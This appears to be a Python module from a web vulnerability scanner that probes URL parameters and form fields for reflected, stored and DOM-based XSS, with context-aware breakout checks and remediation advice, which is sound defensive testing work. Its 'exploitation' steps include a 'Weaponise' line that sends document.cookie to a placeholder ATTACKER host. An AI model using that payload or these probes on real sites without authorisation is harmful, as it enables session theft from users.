"""
xss_detect — context-aware XSS detection on URL parameters and form fields (reflected, stored
and DOM-based).

Three passes, escalating in fidelity:
  1. Reflected — inject a harmless alphanumeric canary and find WHERE it is reflected (HTML text,
     an HTML attribute, inside a <script> string, or an HTML comment), then inject the minimal
     breakout sequence for that context and check whether it survives unencoded. A successful
     breakout is a real reflected XSS (High); an encoded reflection is reported Low.
  2. Stored (server-rendered) — submit a form field, then look for the value on a *display* page
     (not just the submission's own response) and confirm a breakout there → High Stored XSS.
  3. DOM-based / stored (browser-verified) — an optional Playwright pass (see scanner/vulns/dom_xss.py)
     that drives headless Chromium to catch payloads written into the DOM by client-side JS
     (e.g. innerHTML), which never appear in the server HTML and only execute in a real browser.

The reflected/stored passes detect reflection/breakout (no JS execution, no CSP bypass); the optional
browser pass confirms actual execution. Active probing is skipped in safe mode.
"""
from __future__ import annotations

import re
import uuid
from collections.abc import Callable
from concurrent.futures import ThreadPoolExecutor, as_completed
from typing import Any
from urllib.parse import parse_qs, urlencode, urlparse, urlunparse

import httpx
from loguru import logger

from scanner import browser as br
from scanner import evidence as ev
from scanner.crawler import Form, fresh_form_fields
from scanner.engine import Finding, ScanEngine, Severity
from scanner.vulns import dom_xss

MODULE = "xss_detect"

_ENCODED = ("&lt;", "&gt;", "&quot;", "&#x27;", "&#39;", "&amp;", "%3c", "%3e")

InjectFn = Callable[[str], "httpx.Response | None"]

# A WAF/CDN block page often reflects the payload but is NOT code execution — never report XSS on it.
# Shared with the injection modules via evidence.is_block_page (single source of the sign list).
_looks_blocked = ev.is_block_page


def _html_ish(resp: httpx.Response) -> bool:
    """True when the response is rendered as HTML by a browser. A JSON (or other non-HTML) API
    response that merely reflects ``<q>`` is NOT executable markup, so reporting HTML/attribute XSS on
    it is a false positive. A missing Content-Type is treated as HTML (classic server-rendered app)."""
    ct = ""
    try:
        ct = resp.headers.get("content-type", "").lower()
    except Exception:  # noqa: BLE001
        return True
    if not ct:
        return True
    # Unambiguous DATA content types: a browser never parses these as HTML, so reflected markup is
    # inert. (text/plain is intentionally left as HTML-ish: many misconfigured apps serve HTML with a
    # missing/plain type, and treating it as data would cause false negatives.)
    return not any(t in ct for t in ("json", "csv", "application/octet-stream"))


# ---------------------------------------------------------------------------
# Context classification
# ---------------------------------------------------------------------------

def _enclosing_quote(segment: str) -> str:
    if segment.count('"') % 2 == 1:
        return '"'
    if segment.count("'") % 2 == 1:
        return "'"
    return ""


def _classify_context(html: str, canary: str) -> set[str]:
    """Return the reflection context(s) of *canary* in *html*."""
    contexts: set[str] = set()
    for m in re.finditer(re.escape(canary), html):
        before = html[:m.start()]
        if before.rfind("<!--") > before.rfind("-->"):
            contexts.add("comment")
        elif before.rfind("<script") > before.rfind("</script"):
            seg = before[before.rfind("<script"):]
            # strip the opening tag so its quotes don't skew the count
            seg = seg.split(">", 1)[1] if ">" in seg else seg
            # A backtick-delimited template literal is a distinct context: `;x();` is inert text
            # there (so the plain-js breakout would false-positive), but ${...} is live substitution.
            if seg.count("`") % 2 == 1:
                contexts.add("js_template")
            elif _enclosing_quote(seg):
                contexts.add("js_string")
            else:
                contexts.add("js")
        elif before.rfind("<") > before.rfind(">"):
            q = _enclosing_quote(before[before.rfind("<"):])
            contexts.add("attr_double" if q == '"' else "attr_single" if q == "'" else "attr_unquoted")
        else:
            contexts.add("html_text")
    return contexts


def _in_script(payload_re: str, nonce: str) -> Callable[[str], bool]:
    """A success check requiring the breakout to land INSIDE a <script> block (not merely reflected
    on an HTML/error/WAF page, which would not execute)."""
    pat = re.compile(r"<script\b[^>]*>(?:(?!</script>).)*?" + payload_re, re.I | re.S)
    return lambda t: pat.search(t) is not None


def _breakouts(ctx: str, nonce: str) -> list[tuple[str, Callable[[str], bool]]]:
    """Return ordered (payload, success_check) candidates that each prove a breakout from *ctx*.

    Several payload shapes per context broadens coverage against naive filters (a blacklist that strips
    ``<script`` but not ``<svg``, one that drops ``>`` but not a space-separated attribute, …) while
    every check still demands the exact breakout survive unencoded — so the verified-proof logic is
    unchanged, just harder to evade.
    """
    tag = f"<q{nonce}>"
    # SVG tag with a slash separator: fires where a filter requires whitespace after '<tagname' or
    # blacklists '<script'/'<img' by name but misses the SVG namespace.
    svg = f"<svg/onlq{nonce}>"
    if ctx in ("html_text", "html"):
        return [(tag, lambda t: tag in t), (svg, lambda t: svg in t)]
    if ctx == "comment":
        return [("-->" + tag, lambda t: ("-->" + tag) in t)]
    if ctx == "attr_double":
        attr = f'" onq{nonce}=1 z="'   # inject an event-handler attribute WITHOUT closing the tag
        return [('">' + tag, lambda t: ('">' + tag) in t), (attr, lambda t: attr in t)]
    if ctx == "attr_single":
        attr = f"' onq{nonce}=1 z='"
        return [("'>" + tag, lambda t: ("'>" + tag) in t), (attr, lambda t: attr in t)]
    if ctx == "attr_unquoted":
        return [(f" onq{nonce}=1>{tag}", lambda t: tag in t),
                (f" onq{nonce}=1 ", lambda t: f"onq{nonce}=1" in t)]
    if ctx == "js":
        payload = f";q{nonce}();"
        return [(payload, _in_script(re.escape(payload), nonce))]
    if ctx == "js_string":
        # The breakout must land INSIDE a <script> block with the quote unescaped — a bare reflection
        # of "';q{nonce}" elsewhere on the page (HTML text, an error/WAF page) is not code execution.
        payload = f"';q{nonce}='"
        return [(payload, _in_script(r"(?<!\\)';q" + re.escape(nonce), nonce))]
    if ctx == "js_template":
        # Inside a template literal, ${...} is live substitution: an unescaped ${q<nonce>} proves an
        # attacker could run ${alert(1)}. A backtick breakout also closes the literal outright.
        sub = f"${{q{nonce}}}"
        btick = f"`;q{nonce}();`"
        return [(sub, _in_script(r"\$\{q" + re.escape(nonce) + r"\}", nonce)),
                (btick, _in_script(r"`;q" + re.escape(nonce) + r"\(\);", nonce))]
    return [(tag, lambda t: tag in t)]


_CTX_LABEL = {
    "html_text": "HTML text", "html": "HTML", "comment": "HTML comment",
    "attr_double": 'double-quoted attribute', "attr_single": "single-quoted attribute",
    "attr_unquoted": "unquoted attribute", "js": "inline <script>", "js_string": "JS string",
    "js_template": "JS template literal",
}

# Context-specific remediation — a generic "encode output" line is less actionable than naming the
# exact encoding the sink needs. The shared tail (auto-escaping templates + CSP) is appended to all.
_CTX_REMEDIATION = {
    "html_text": "HTML-entity-encode the value on output (& < > \" '); never write raw user input into "
                 "the page body.",
    "html": "HTML-entity-encode the value on output; never write raw user input into the page body.",
    "comment": "Do not place user input inside HTML comments; strip '-->' and HTML-encode the value.",
    "attr_double": "HTML-attribute-encode the value and keep the attribute quoted; reject quotes/angle "
                   "brackets for attributes that cannot contain them.",
    "attr_single": "HTML-attribute-encode the value and keep the attribute quoted.",
    "attr_unquoted": "Always quote HTML attributes and attribute-encode the value — an unquoted "
                     "attribute breaks out on whitespace alone.",
    "js": "Never interpolate user input into inline <script>. Pass data via a JSON block or a data-* "
          "attribute and read it from JS; if unavoidable, JavaScript-string-encode it.",
    "js_string": "JavaScript-string-encode the value (\\xHH / \\uHHHH for quotes, backslash, newlines) "
                 "or, better, deliver it as JSON rather than concatenating into a JS string.",
    "js_template": "Do not interpolate user input into a template literal; ${...} is live code. Pass the "
                   "value as JSON/data-* and insert it with textContent, never into executable JS.",
}

# What the attacker gains — kept short; the same for every exploitable XSS.
_XSS_IMPACT = ("Impact: an attacker can run arbitrary JavaScript in a victim's browser in this site's "
               "origin — steal session cookies/tokens, perform actions as the victim, capture "
               "keystrokes or deface the page.")


# ---------------------------------------------------------------------------
# Finding factory
# ---------------------------------------------------------------------------

def _finding(where: str, ctx: str, payload: str, severity: Severity, confidence: str,
             proof_url: str | None = None, evidence: list[str] | None = None,
             kind: str = "Reflected") -> Finding:
    verb = "stored and reflected" if kind == "Stored" else "reflected"
    if severity != Severity.HIGH:
        title = f"{kind} Input Reflected (encoded, informational): {where}"
        desc = (f"Input to {where} is {verb} in the response but its special characters are encoded for "
                "the detected context(s), so no breakout was possible. This is informational — a "
                "reflection point to keep in mind, not a confirmed vulnerability (the browser-verified "
                "pass catches encoded-but-executable cases separately).")
    else:
        title = f"{kind} XSS: {where} [{_CTX_LABEL.get(ctx, ctx)}]"
        desc = (f"Input to {where} is {verb} in a {_CTX_LABEL.get(ctx, ctx)} context and a breakout "
                f"payload survived unencoded (payload: {payload!r}). This is an exploitable "
                f"{kind.lower()} XSS. {_XSS_IMPACT}")
        if proof_url:
            desc += ("\n\nThe clickable proof link opens the injected request — in a browser it may "
                     "execute the payload (e.g. pop an alert). Verify/exploit with dalfox:\n"
                     f'  dalfox url "{proof_url}"')
    raw: dict[str, Any] = {"location": where, "context": ctx, "payload": payload, "confidence": confidence,
           "evidence": evidence or [f"injected into {where}: {ev.note(payload)[:80]}"]}
    if proof_url:
        raw["proof_url"] = proof_url
    # Only a confirmed (breakout) reflected XSS is exploitable — the encoded LOW case is not.
    if severity == Severity.HIGH:
        raw["verified"] = True
        raw["verification"] = (f"breakout payload survived unencoded in a "
                               f"{_CTX_LABEL.get(ctx, ctx)} context")
        target = proof_url or "<the injected request>"
        raw["exploitation"] = [
            {"step": 1, "description": "Confirm execution and auto-discover working payloads.",
             "command": f'dalfox url "{target}"'},
            {"step": 2, "description": "Weaponise: exfiltrate the victim's session cookie to your server.",
             "command": '<script>new Image().src="https://ATTACKER/c?"+document.cookie</script>'},
        ]
    ctx_rec = _CTX_REMEDIATION.get(ctx)
    if ctx_rec and severity == Severity.HIGH:
        recommendation = (ctx_rec + " Prefer an auto-escaping template engine, and add a strict "
                          "Content-Security-Policy as defence in depth.")
    else:
        recommendation = ("Context-encode all user input on output (HTML/attribute/JS/URL encoding as "
                          "appropriate), prefer auto-escaping templates, and add a strict "
                          "Content-Security-Policy.")
    return Finding(
        module=MODULE, title=title, description=desc,
        severity=severity,
        recommendation=recommendation,
        raw=raw,
    )


# ---------------------------------------------------------------------------
# Core test
# ---------------------------------------------------------------------------

def _probe(inject: InjectFn, where: str,
           proof: Callable[[str], str] | None = None) -> Finding | None:
    nonce = uuid.uuid4().hex[:10]
    canary = f"hx{nonce}"
    resp = inject(canary)
    # A blocked/WAF page that echoes the canary is not a reflection point we can trust.
    if resp is None or _looks_blocked(resp) or canary not in resp.text:
        return None

    for ctx in _classify_context(resp.text, canary):
        for payload, success in _breakouts(ctx, nonce):
            r2 = inject(payload)
            # The breakout must succeed on a real, HTML-rendered application response — not a WAF/CDN
            # block page that merely reflects the payload, nor a JSON/non-HTML API response where the
            # reflected markup is inert data rather than executable HTML.
            if r2 is not None and not _looks_blocked(r2) and _html_ish(r2) and success(r2.text):
                proof_url = proof(payload) if proof else None
                evidence = [f"injected into {where}: {ev.note(payload)[:80]}"] + ev.from_response(
                    r2, indicator=f"breakout survived unencoded in {_CTX_LABEL.get(ctx, ctx)} context")
                return _finding(where, ctx, payload, Severity.HIGH, "high", proof_url, evidence)

    # Reflected but no breakout achieved → encoded/sanitised, informational only (not an alert).
    return _finding(where, "reflected", canary, Severity.INFO, "low",
                    evidence=[f"injected into {where}: {ev.note(canary)[:80]}"]
                    + ev.from_response(resp, indicator="canary reflected but special characters encoded"))


def _display_urls(engine: ScanEngine, form: Form) -> list[str]:
    """Pages where a stored form value is likely to resurface (deduped)."""
    urls: list[str] = []
    for u in (form.source_url, form.action, engine.url):
        if u and u not in urls:
            urls.append(u)
    return urls


def _probe_stored(engine: ScanEngine, form: Form, field: str) -> Finding | None:
    """Submit a form field, then look for the value on a *display* page (server-rendered stored XSS).

    The reflected probe only inspects the submission's own response; a stored XSS only resurfaces when
    a later page renders the saved value. This submits a canary, finds a display page that echoes it,
    then submits a context breakout and re-fetches that page to confirm it survives unencoded.
    Client-rendered sinks (value injected into the DOM by JS) won't appear here — that is the
    browser-verified pass's job.
    """
    inject = _form_injector(engine, form, field)
    nonce = uuid.uuid4().hex[:10]
    canary = f"hs{nonce}"
    if inject(canary) is None:
        return None

    target_url, base = None, None
    for url in _display_urls(engine, form):
        r = _get(engine, url)
        if r is not None and not _looks_blocked(r) and canary in r.text:
            target_url, base = url, r
            break
    if target_url is None or base is None:
        return None  # not stored server-side (or client-rendered → browser-verified pass)

    where = f"form field '{field}' ({form.method.upper()} {form.action}) → stored, rendered on {target_url}"
    for ctx in _classify_context(base.text, canary):
        for payload, success in _breakouts(ctx, nonce):
            inject(payload)
            r2 = _get(engine, target_url)
            if r2 is not None and not _looks_blocked(r2) and success(r2.text):
                evidence = [f"submitted to '{field}': {ev.note(payload)[:80]}",
                            f"breakout resurfaced unencoded on {target_url}"] + ev.from_response(
                    r2, indicator=f"stored breakout survived in {_CTX_LABEL.get(ctx, ctx)} context")
                return _finding(where, ctx, payload, Severity.HIGH, "high", evidence=evidence, kind="Stored")

    # Stored and echoed, but special characters were encoded → informational only, not an alert.
    return _finding(where, "reflected", canary, Severity.INFO, "low", kind="Stored",
                    evidence=[f"submitted to '{field}': {ev.note(canary)[:80]}",
                              f"value stored and echoed on {target_url} but special characters encoded"]
                    + ev.from_response(base, indicator="stored value reflected but encoded"))


# ---------------------------------------------------------------------------
# Injection helpers
# ---------------------------------------------------------------------------

def _inject_url_param(url: str, param: str, payload: str) -> str:
    parsed = urlparse(url)
    params = parse_qs(parsed.query, keep_blank_values=True)
    params[param] = [payload]
    return urlunparse(parsed._replace(query=urlencode(params, doseq=True)))


def _get(engine: ScanEngine, url: str) -> httpx.Response | None:
    try:
        return engine.request("GET", url)
    except httpx.HTTPError as exc:
        logger.debug(f"xss_detect: {url} → {exc}")
        return None


def _url_injector(engine: ScanEngine, url: str, param: str) -> InjectFn:
    return lambda payload: _get(engine, _inject_url_param(url, param, payload))


def _form_injector(engine: ScanEngine, form: Form, field: str) -> InjectFn:
    def inject(payload: str) -> httpx.Response | None:
        # Refresh hidden tokens (ASP.NET __VIEWSTATE/__EVENTVALIDATION, CSRF) right before submitting,
        # so a stateful framework doesn't reject the postback with an error page that hides the payload.
        data = {**fresh_form_fields(engine, form), field: payload}
        try:
            if form.method == "post":
                return engine.request("POST", form.action, data=data)
            return engine.request("GET", form.action, params=data)
        except httpx.HTTPError as exc:
            logger.debug(f"xss_detect: form {form.action} → {exc}")
            return None
    return inject


# ---------------------------------------------------------------------------
# Entry point
# ---------------------------------------------------------------------------

def _input_name(text: str) -> str | None:
    """Pull the quoted input name from a finding location, e.g. "form field 'timer' (GET …)" → timer."""
    m = re.search(r"'([^']+)'", text or "")
    return m.group(1) if m else None


def run(engine: ScanEngine) -> list[Finding]:
    if engine.is_safe_mode():
        logger.info("xss_detect: safe mode — skipping")
        return [Finding(MODULE, "XSS Scan Skipped (Safe Mode)",
                        "Active XSS probing was skipped because safe mode is enabled.",
                        Severity.INFO, "Re-run without safe mode on an authorised target.",
                        {"reason": "safe_mode", "confidence": "high"})]

    crawl = engine.get_crawl()
    candidate_urls = list(crawl.parametrised_urls)
    if urlparse(engine.url).query and engine.url not in candidate_urls:
        candidate_urls.insert(0, engine.url)

    seen: set[str] = set()
    url_work: list[tuple[str, str]] = []
    for url in candidate_urls:
        for param in parse_qs(urlparse(url).query, keep_blank_values=True):
            if param not in seen:
                seen.add(param)
                url_work.append((url, param))

    form_work: list[tuple[Form, str]] = []
    for form in crawl.forms:
        for field in form.fields:
            if field not in seen:
                seen.add(field)
                form_work.append((form, field))

    findings: list[Finding] = []
    if url_work or form_work:
        with ThreadPoolExecutor(max_workers=engine.threads) as pool:
            futures = []
            for url, param in url_work:
                proof = (lambda payload, u=url, p=param: _inject_url_param(u, p, payload))  # noqa: E731 — per-iteration closure
                futures.append(pool.submit(_probe, _url_injector(engine, url, param),
                                           f"URL parameter '{param}'", proof))
            for form, field in form_work:
                # POST forms have no shareable GET proof URL.
                futures.append(pool.submit(_probe, _form_injector(engine, form, field),
                                           f"form field '{field}' ({form.method.upper()} {form.action})"))
                # Stored pass: submit, then look for the value on a display page (server-rendered).
                futures.append(pool.submit(_probe_stored, engine, form, field))
            for future in as_completed(futures):
                result = future.result()
                if result:
                    findings.append(result)

    # Browser-verified DOM XSS — catches client-rendered sinks (innerHTML, location.hash…) that never
    # appear in the server HTML: the URL-fragment vector (e.g. XSS-game level 3, no form needed) and the
    # stored form vector (e.g. level 2). Optional: needs Playwright + Chromium and degrades to a single
    # INFO hint when the browser is unavailable.
    dom_pages = dom_xss.candidates(engine)
    if dom_pages:
        if br.ensure_chromium():
            verified_names: set[str] = set()
            for hit in dom_xss.verify(engine, dom_pages, url_work):
                findings.append(dom_xss.to_finding(hit))
                if hit.vector in ("param", "form"):
                    verified_names.add(_input_name(hit.field) or hit.field)
            # A browser-verified HIGH for an input supersedes the httpx "reflected but encoded"
            # informational note for the same input name (e.g. a GET form field feeding an
            # event-handler attribute, where the server entity-encodes the quote but the browser
            # decodes it before running the JS). Match the encoded note by its context marker so other
            # INFO summaries (no reflection / browser-unavailable) are never removed.
            if verified_names:
                findings = [f for f in findings if not (
                    f.severity == Severity.INFO
                    and f.raw.get("context") == "reflected"
                    and _input_name(f.raw.get("location") or "") in verified_names)]
        else:
            findings.append(Finding(
                MODULE, "DOM/Stored XSS Verification Skipped (no browser)",
                "A browser-verified XSS pass needs a headless browser. Install it with "
                "'pip install playwright && playwright install chromium' to verify DOM-based, stored and "
                "event-handler XSS (URL-fragment, form and reflected-parameter sinks) that an HTTP-only "
                "check can misread.",
                Severity.INFO, "", {"reason": "browser_unavailable", "confidence": "high"}))

    if not findings:
        total = len(url_work) + len(form_work)
        return [Finding(MODULE, "XSS: No Reflection Detected",
                        f"Tested {total} input(s) with context-aware + browser probes; nothing fired.",
                        Severity.INFO, "", {"inputs_tested": total, "confidence": "high"})]
    return findings
